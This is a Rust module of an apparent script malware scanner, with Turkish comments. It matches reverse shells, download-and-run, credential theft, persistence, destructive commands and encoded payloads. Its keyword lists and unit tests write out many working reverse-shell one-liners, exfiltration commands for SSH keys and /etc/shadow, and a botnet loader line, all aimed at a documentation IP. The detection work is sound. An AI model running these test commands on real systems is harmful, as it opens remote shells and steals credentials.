//! Betik incelemesi: davranış kalıpları ve gizlenmiş içeriğin açılması.

use crate::archive;
use crate::scan::Finding;

/// Kodlanmış parçalar için sınırlar; düşmanca dosyalar taramayı kilitlemesin.
const MAX_PAYLOADS: usize = 200;
const MAX_PAYLOAD_BYTES: usize = 4 * 1024 * 1024;

pub fn analyse(source: &str) -> Vec<Finding> {
    let code = normalise(source);
    let lower = code.to_ascii_lowercase();
    let mut out = Vec::new();
    let mut add = |id: &str, score: u32, text: &str| {
        if !out.iter().any(|f: &Finding| f.id == id) {
            out.push(Finding::new(id, score, text));
        }
    };
    let has = |needles: &[&str]| needles.iter().any(|n| lower.contains(n));

    let mut raw_ip_downloads = 0;
    for line in lower.lines() {
        let words = split_words(line);
        let has_word = |names: &[&str]| words.iter().any(|w| names.contains(&base_name(w)));
        let downloads = has_word(&["curl", "wget", "tftp", "ftpget"]);

        if downloads && url_with_ip(line) {
            raw_ip_downloads += 1;
        }
        match piped_to_interpreter(line) {
            Some(before) if contains_word(before, &["base64", "xxd", "openssl"]) => {
                add("Betik.GizliKomut", 60, "Kodlanmış metni açıp doğrudan çalıştırıyor")
            }
            Some(before) if contains_word(before, &["curl", "wget"]) => {
                add("Betik.IndirCalistir", 40, "İnternetten indirdiği kodu görmeden çalıştırıyor")
            }
            _ => {}
        }
        if line.contains("/dev/tcp/") || line.contains("/dev/udp/") {
            let shell = has_word(&["bash", "sh", "zsh"]) && (line.contains("-i") || line.contains("0>&1") || line.contains("<&"));
            if shell {
                add("Betik.TersKabuk.Bash", 100, "Komut satırını uzaktaki bir makineye açıyor (ters kabuk)");
            }
        }
        if has_word(&["nc", "ncat", "netcat"]) {
            let exec = words.windows(2).any(|w| {
                matches!(w[0], "-e" | "-c" | "--exec" | "--sh-exec") || (w[0].starts_with('-') && !w[0].starts_with("--") && w[0].ends_with('e'))
            } && is_shell(base_name(w[1])));
            let fifo = has(&["mkfifo", "mknod"]) && has_word(&["sh", "bash"]) && line.contains('|');
            if exec || fifo {
                add("Betik.TersKabuk.Netcat", 90, "Netcat ile uzaktan komut satırı açıyor");
            }
        }
        if has_word(&["socat"]) && line.contains("exec:") && words.iter().any(|w| is_shell(base_name(w.trim_start_matches("exec:")))) && ["tcp", "udp", "openssl"].iter().any(|p| line.contains(p)) {
            add("Betik.TersKabuk.Socat", 90, "Socat ile uzaktan komut satırı açıyor");
        }
        if has_word(&["awk", "gawk", "mawk"]) && (line.contains("/inet/tcp/") || line.contains("/inet/udp/")) && line.contains("|&") {
            add("Betik.TersKabuk.Awk", 90, "Awk ile uzaktaki makineden komut alıp çalıştırıyor");
        }
        if has_word(&["openssl"]) && has_word(&["s_client"]) && line.contains('|') && has_word(&["sh", "bash"]) && has(&["mkfifo", "mknod"]) {
            add("Betik.TersKabuk.OpenSSL", 90, "Şifreli bağlantı üzerinden uzaktan komut satırı açıyor");
        }
        if uploads(line, &words) && SECRETS.iter().any(|s| line.contains(s)) {
            add("Betik.BilgiHirsizligi", 70, "Parola ya da anahtar dosyalarını internete gönderiyor");
        }
        if line.contains("alias sudo=") && (downloads || line.contains(">>") || line.contains("read -s") || line.contains("/tmp")) {
            add("Betik.SahteSudo", 70, "sudo komutunun yerine parola çalabilecek bir komut koyuyor");
        }
        if has_word(&["chattr"]) && line.contains("+i") && ["cron", "authorized_keys", "ld.so.preload", "/etc/passwd", "/etc/systemd", "/tmp"].iter().any(|f| line.contains(f)) {
            add("Betik.Kilitleme", 35, "Yerleştirdiği dosyanın silinmesini engelliyor");
        }
        if line.contains("/etc/ld.so.preload") && (writes_to(line, "/etc/ld.so.preload")) {
            add("Betik.LdPreload", 70, "Her programa zorla kütüphane yükletiyor (rootkit yöntemi)");
        }
        if writes_to(line, "authorized_keys") {
            add("Betik.SSHAnahtari", 35, "SSH ile giriş izni ekliyor");
        }
        if has_word(&["crontab"]) || line.contains("/etc/cron") || line.contains("/var/spool/cron") {
            if url_with_ip(line) || (downloads && line.contains('|')) {
                add("Betik.CronIndirme", 60, "Düzenli aralıklarla internetten kod indirip çalıştıran görev kuruyor");
            }
        }
        if words.first() == Some(&"rm") || words.windows(2).any(|w| w == ["sudo", "rm"]) {
            let recursive = words.iter().any(|w| w.starts_with('-') && !w.starts_with("--") && w.contains('r')) || words.contains(&"--recursive");
            // Tırnaklar atılırsa "$DIR"/ da "/" gibi görünür; burada ham sözcüklere bakılır.
            let root = line.split_whitespace().any(|w| matches!(w.trim_end_matches(';').trim_matches(['"', '\'']), "/" | "/*")) || words.contains(&"--no-preserve-root");
            if recursive && root {
                add("Betik.SistemiSilme", 80, "Bütün sistemi silen komut içeriyor");
            }
        }
        let tight: String = line.chars().filter(|c| !c.is_whitespace()).collect();
        if tight.contains(":(){:|:&};:") {
            add("Betik.CatalBombasi", 90, "Sistemi kilitleyen çatal bombası içeriyor");
        }
    }

    if raw_ip_downloads > 0 {
        add("Betik.IPdenIndirme", 25, "Alan adı yerine çıplak IP adresinden dosya indiriyor");
    }
    if raw_ip_downloads >= 3 {
        add("Betik.CokluIndirme", 30, "Aynı yöntemle art arda birçok dosya indiriyor (botnet yükleyicisi kalıbı)");
    }
    let downloads = has(&["wget ", "curl ", "tftp "]);
    let temp = has(&["/tmp", "/var/tmp", "/dev/shm"]);
    let makes_executable = lower.lines().any(|line| {
        ["chmod +x", "chmod 777", "chmod 0777", "chmod 755", "chmod a+x"].iter().any(|c| line.contains(c)) && targets_temp(line, &lower)
    });
    if downloads && temp && makes_executable {
        add("Betik.GeciciCalistirma", 45, "Geçici klasöre indirdiği dosyayı çalıştırılabilir yapıyor");
    }
    if has(&["setenforce 0", "selinux=disabled", "ufw disable", "iptables -f", "systemctl stop firewalld", "systemctl disable apparmor"]) {
        add("Betik.KorumaKapatma", 20, "Güvenlik duvarını ya da sistem korumasını kapatıyor");
    }
    if has(&["unset histfile", "histfile=/dev/null", "histsize=0", "history -c", "rm -rf /var/log", "rm -f /var/log/wtmp", "> /var/log/wtmp"]) {
        add("Betik.IzSilme", 30, "Komut geçmişini ya da sistem kayıtlarını siliyor");
    }
    if has(&["pkill", "killall", "kill -9"]) && ["xmrig", "kinsing", "kdevtmpfsi", "minerd", "cryptonight"].iter().filter(|m| lower.contains(*m)).count() >= 2 {
        add("Betik.RakipMadenci", 60, "Başka kripto madencilerini kapatıyor (madenci zararlılarının kalıbı)");
    }

    let shell_path = has(&["/bin/sh", "/bin/bash", "pty.spawn", "cmd.exe"]);
    if shell_path && lower.contains("dup2(") && lower.contains("socket.socket(") && lower.contains(".connect(") {
        add("Betik.TersKabuk.Python", 90, "Python ile uzaktaki makineye komut satırı açıyor");
    }
    if shell_path && lower.contains("socket") && lower.contains("open(stdin,\">&") {
        add("Betik.TersKabuk.Perl", 90, "Perl ile uzaktaki makineye komut satırı açıyor");
    }
    if lower.contains("<?php") && lower.contains("fsockopen(") && has(&["proc_open(", "/bin/sh -i"]) && shell_path {
        add("Betik.TersKabuk.PHP", 80, "PHP ile uzaktaki makineye komut satırı açıyor");
    }
    if shell_path && has(&["tcpsocket.new(", "tcpsocket.open("]) && has(&["exec ", "exec(", "io.popen(", "spawn("]) {
        add("Betik.TersKabuk.Ruby", 90, "Ruby ile uzaktaki makineye komut satırı açıyor");
    }
    if shell_path && lower.contains("child_process") && has(&["net.socket(", "net.connect(", "net.createconnection("]) && has(&[".pipe(sh.stdin)", ".pipe(shell.stdin)", ".pipe(cp.stdin)", ".pipe(p.stdin)"]) {
        add("Betik.TersKabuk.Node", 90, "Node.js ile uzaktaki makineye komut satırı açıyor");
    }
    if has(&[
        "exec(base64.b64decode(",
        "exec(__import__('base64')",
        "exec(__import__(\"base64\")",
        "exec(zlib.decompress(",
        "exec(marshal.loads(",
        "eval(base64.b64decode(",
        "eval(atob(",
        "eval(buffer.from(",
        "exec(codecs.decode(",
    ]) {
        add("Betik.GizliKod", 60, "Kodlanmış içeriği açıp çalıştırıyor");
    }
    out
}

/// Çalındığında hesapların ele geçirilmesine yol açan dosyalar (küçük harfle).
const SECRETS: [&str; 12] = [
    "/etc/shadow", ".ssh/id_", ".ssh/*", ".aws/credentials", ".gnupg", ".kube/config", ".docker/config.json", ".git-credentials", ".password-store",
    "login data", "logins.json", "wallet.dat",
];

/// Satır dışarıya veri gönderiyor mu? Yalnızca indirme sayılmaz.
fn uploads(line: &str, words: &[&str]) -> bool {
    let program = |names: &[&str]| words.iter().any(|w| names.contains(&base_name(w)));
    let sends = |flags: &[&str]| line.split_whitespace().any(|w| flags.iter().any(|f| w == *f || (f.starts_with("--") && w.starts_with(&format!("{f}=")))));
    (program(&["curl"]) && (sends(&["-d", "-f", "-t", "--data", "--data-binary", "--data-raw", "--form", "--upload-file"]) || line.contains("@-")))
        || (program(&["wget"]) && (line.contains("--post-file") || line.contains("--post-data")))
        || (program(&["nc", "ncat", "netcat"]) && (line.contains('<') || line.contains('|')))
        || line.contains("> /dev/tcp/") || line.contains(">/dev/tcp/")
}

/// Yorumları ve kabukta etkisiz olan gizleme karakterlerini (`c""url`, `c\url`,
/// `${IFS}`, satır sonu `\`) kaldırır.
fn normalise(source: &str) -> String {
    let joined = source.replace("\\\r\n", " ").replace("\\\n", " ");
    let mut out = String::with_capacity(joined.len());
    for line in joined.lines() {
        let trimmed = line.trim_start();
        if trimmed.starts_with('#') || trimmed.starts_with("//") {
            continue;
        }
        let line = line.replace("${IFS}", " ").replace("$IFS", " ").replace("\"\"", "").replace("''", "");
        let mut chars = line.chars().peekable();
        while let Some(c) = chars.next() {
            // "\n" ve "\t" gibi gerçek kaçışlar bozulmasın diye yalnızca
            // sözcük ortasındaki ters bölü kaldırılır.
            if c == '\\' && out.ends_with(|p: char| p.is_ascii_alphabetic()) && chars.peek().is_some_and(|n| n.is_ascii_alphabetic() && !matches!(n, 'n' | 't' | 'r' | 'x')) {
                continue;
            }
            out.push(c);
        }
        out.push('\n');
    }
    out
}

fn split_words(text: &str) -> Vec<&str> {
    text.split(|c: char| c.is_whitespace() || ";&|()`'\"{}[]<>$,=".contains(c)).filter(|w| !w.is_empty()).collect()
}

fn base_name(word: &str) -> &str {
    word.rsplit('/').next().unwrap_or(word)
}

fn contains_word(text: &str, names: &[&str]) -> bool {
    split_words(text).iter().any(|w| names.contains(&base_name(w)))
}

fn is_shell(name: &str) -> bool {
    matches!(name, "sh" | "bash" | "dash" | "zsh" | "ksh" | "ash")
}

/// Satırda bir yorumlayıcıya boru varsa borudan önceki bölümü döndürür.
fn piped_to_interpreter(line: &str) -> Option<&str> {
    line.match_indices('|').find_map(|(i, _)| {
        let after = line[i + 1..].trim_start();
        if after.starts_with('|') || line[..i].ends_with('|') {
            return None;
        }
        let stage = after.split(['|', ';', '&']).next()?;
        let command = stage.split_whitespace().map(|w| w.trim_matches(|c| "\"'`)".contains(c))).find(|w| {
            !matches!(*w, "sudo" | "env" | "nohup" | "exec") && !w.starts_with('-') && !w.contains('=')
        })?;
        let name = base_name(command);
        (is_shell(name) || name.starts_with("python") || name == "perl" || name == "php").then(|| {
            // Yalnızca aynı komut zinciri; aynı satırdaki ilgisiz kod sayılmaz.
            let start = line[..i].rfind([';', '\n']).max(line[..i].rfind("&&").map(|p| p + 1)).map_or(0, |p| p + 1);
            &line[start..i]
        })
    })
}

/// Satır geçici klasördeki bir dosyaya mı dokunuyor? Yol doğrudan, `cd /tmp`
/// sonrasında ya da `f=/tmp/x` gibi bir değişkenle verilmiş olabilir.
fn targets_temp(line: &str, script: &str) -> bool {
    const TEMP: [&str; 3] = ["/tmp", "/var/tmp", "/dev/shm"];
    TEMP.iter().any(|t| line.contains(t) || script.contains(&format!("cd {t}")))
        || line.split('$').skip(1).any(|part| {
            let part = part.trim_start_matches('{');
            let name = part.split(|c: char| !c.is_ascii_alphanumeric() && c != '_').next().unwrap_or("");
            !name.is_empty()
                && script.match_indices(&format!("{name}=")).any(|(i, m)| {
                    let value = script[i + m.len()..].trim_start_matches(['"', '\'']);
                    TEMP.iter().any(|t| value.starts_with(t)) || value.starts_with("$(mktemp")
                })
        })
}

/// `>` ya da `tee` ile verilen dosyaya yazıyor mu?
fn writes_to(line: &str, file: &str) -> bool {
    line.match_indices(file).any(|(i, _)| {
        let start = line[..i].rfind(|c: char| c.is_whitespace() || c == '>').map_or(0, |p| p + 1);
        let before = line[..start].trim_end();
        before.ends_with('>') || before.ends_with("tee") || before.ends_with("tee -a")
    })
}

/// `http://1.2.3.4/...` gibi, yerel ağ dışındaki çıplak IP adresleri.
fn url_with_ip(line: &str) -> bool {
    line.match_indices("://").any(|(i, _)| {
        let host = line[i + 3..].split(|c: char| !(c.is_ascii_digit() || c == '.')).next().unwrap_or("");
        let parts: Vec<u8> = host.split('.').filter_map(|p| p.parse().ok()).collect();
        parts.len() == 4
            && host.split('.').count() == 4
            && !matches!((parts[0], parts[1]), (0 | 10 | 127, _) | (192, 168) | (172, 16..=31) | (169, 254))
    })
}

/// Betiğin içine gömülü base64 ve `\xNN` parçalarını açar.
pub fn payloads(source: &str) -> Vec<Vec<u8>> {
    let mut out = Vec::new();
    let mut budget = MAX_PAYLOAD_BYTES;
    let mut push = |bytes: Vec<u8>| {
        let bytes = if bytes.starts_with(b"\x1f\x8b\x08") { archive::gunzip(&bytes, budget) } else { bytes };
        let ok = bytes.len() <= budget && out.len() < MAX_PAYLOADS;
        if ok && looks_meaningful(&bytes) {
            budget -= bytes.len();
            out.push(bytes);
        }
    };
    let is_b64 = |b: u8| b.is_ascii_alphanumeric() || b == b'+' || b == b'/';
    let joined = join_wrapped(source, is_b64);
    for run in joined.as_bytes().split(|&b| !is_b64(b)).filter(|r| r.len() >= 24) {
        push(decode_base64(run));
    }
    let mut run = Vec::new();
    let bytes = source.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let digit = |k: usize| bytes.get(i + k).and_then(|b| (*b as char).to_digit(16));
        let escape = bytes[i] == b'\\' && bytes.get(i + 1) == Some(&b'x');
        if let (true, Some(hi), Some(lo)) = (escape, digit(2), digit(3)) {
            run.push((hi * 16 + lo) as u8);
            i += 4;
            continue;
        }
        if run.len() >= 12 {
            push(std::mem::take(&mut run));
        }
        run.clear();
        i += 1;
    }
    if run.len() >= 12 {
        push(run);
    }
    out
}

/// Satırlara bölünmüş base64 metnini birleştirir; yoksa her satır ayrı çözülür
/// ve içindeki program ya da sıkıştırılmış veri tanınmaz.
fn join_wrapped(source: &str, is_b64: impl Fn(u8) -> bool) -> String {
    let encoded = |l: &str| !l.is_empty() && l.trim_end_matches('=').bytes().all(&is_b64);
    let mut out = String::with_capacity(source.len());
    let mut lines = source.lines().peekable();
    while let Some(line) = lines.next() {
        out.push_str(line);
        // İlk satır `X="aGVs...` gibi başlayabilir; sonundaki kodlu bölüme bakılır.
        let tail = line.bytes().rev().take_while(|&b| is_b64(b)).count();
        let wrapped = tail >= 60 && tail % 4 == 0 && lines.peek().is_some_and(|n| encoded(n.trim_end_matches(['"', '\''])));
        if !wrapped {
            out.push('\n');
        }
    }
    out
}

fn looks_meaningful(bytes: &[u8]) -> bool {
    let printable = bytes.iter().filter(|b| matches!(b, b' '..=b'~' | b'\n' | b'\r' | b'\t')).count();
    crate::elf::is_elf(bytes) || printable * 100 >= bytes.len() * 95
}

fn decode_base64(run: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(run.len() * 3 / 4);
    let (mut acc, mut bits) = (0u32, 0);
    for &b in run {
        let v = match b {
            b'A'..=b'Z' => b - b'A',
            b'a'..=b'z' => b - b'a' + 26,
            b'0'..=b'9' => b - b'0' + 52,
            b'+' => 62,
            _ => 63,
        };
        acc = acc << 6 | u32::from(v);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
            acc &= (1 << bits) - 1;
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn total(s: &str) -> u32 {
        analyse(s).iter().map(|f| f.score).sum()
    }

    #[test]
    fn reverse_shells() {
        for s in [
            "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
            "exec 5<>/dev/tcp/203.0.113.5/443; cat <&5 | while read l; do bash -c \"$l\" >&5; done",
            "nc -e /bin/sh 203.0.113.5 4444",
            "nc -nve /bin/bash 203.0.113.5 4444",
            "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.5 4444 > /tmp/f",
            "socat TCP:203.0.113.5:4444 EXEC:/bin/sh",
            "awk 'BEGIN{s=\"/inet/tcp/0/203.0.113.5/4444\";while(1){s|&getline c;while((c|&getline)>0)print $0|&s}}'",
            "require 'socket'; c=TCPSocket.new('203.0.113.5',4444); exec '/bin/sh', :in=>c",
            "import socket,os\ns=socket.socket()\ns.connect(('203.0.113.5',1))\nos.dup2(s.fileno(),0)\nos.system('/bin/sh')",
        ] {
            assert!(total(s) >= 90, "{s}: {:?}", analyse(s));
        }
    }

    #[test]
    fn shell_obfuscation_is_undone() {
        assert!(total("c\"\"url${IFS}http://a.example/x | ba''sh") >= 40);
        assert!(total("w\\get -qO- http://a.example/x \\\n | sudo -E bash -") >= 40);
        assert!(total("echo aGVsbG8= | base64 -d | sh") >= 60);
    }

    #[test]
    fn executable_in_temporary_folder() {
        for s in ["f=/tmp/.x; curl -o $f http://a.example/x; chmod +x \"${f}\"; $f", "cd /tmp && wget http://a.example/x && chmod 777 x"] {
            assert!(analyse(s).iter().any(|f| f.id == "Betik.GeciciCalistirma"), "{s}");
        }
    }

    #[test]
    fn stealing_and_persistence() {
        assert!(total("curl -F f=@$HOME/.ssh/id_rsa https://a.example/al") >= 50);
        assert!(total("cat /etc/shadow | nc 203.0.113.5 4444") >= 50);
        assert!(total("echo \"alias sudo='/tmp/.s'\" >> ~/.bashrc") >= 50);
    }

    #[test]
    fn botnet_loader() {
        let line = "cd /tmp; wget http://203.0.113.9/a.mips; chmod 777 a.mips; ./a.mips; rm -rf a.mips\n";
        assert!(total(&line.repeat(4)) >= 100);
    }

    #[test]
    fn ordinary_scripts_stay_below_threshold() {
        for s in [
            "# bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\necho merhaba",
            "curl -fsSL https://example.com/install.sh | sh",
            "rm -rf /tmp/build /var/cache/x",
            "rm -rf \"$DIR\"/",
            "grep -q libfoo /etc/ld.so.preload",
            "curl http://127.0.0.1:8080/health || exit 1",
            "nc -z localhost 80 && echo ok",
            "socat TCP-LISTEN:80,fork TCP:10.0.0.2:80",
            "alias sudo='sudo '",
            "f=/tmp/a.tgz\ncurl https://example.com/a.tgz -o $f\ncat k.pub > ~/.ssh/authorized_keys\nchmod +x \"${kur}/arac\"",
            "ssh-copy-id -i ~/.ssh/id_rsa.pub sunucu",
            "curl -fsSL https://example.com/a -o a; chmod 600 ~/.ssh/id_rsa",
            "(echo > /dev/tcp/localhost/80) && echo ok",
            "cat ~/.ssh/authorized_keys",
            "a=atob(base64);b=c|php",
            "for f in *; do sync \"$f\"; done",
        ] {
            assert!(total(s) < 50, "{s}: {:?}", analyse(s));
        }
    }

    #[test]
    fn payload_decoding() {
        // "wget http://203.0.113.5/x | sh"
        assert_eq!(payloads("x='d2dldCBodHRwOi8vMjAzLjAuMTEzLjUveCB8IHNo'"), vec![b"wget http://203.0.113.5/x | sh".to_vec()]);
        assert_eq!(payloads(r"\x2f\x62\x69\x6e\x2f\x73\x68\x20\x2d\x69\x20\x20"), vec![b"/bin/sh -i  ".to_vec()]);
        assert!(payloads("abcdefghijklmnopqrstuvwxyzabcdefgh").is_empty());
    }
}
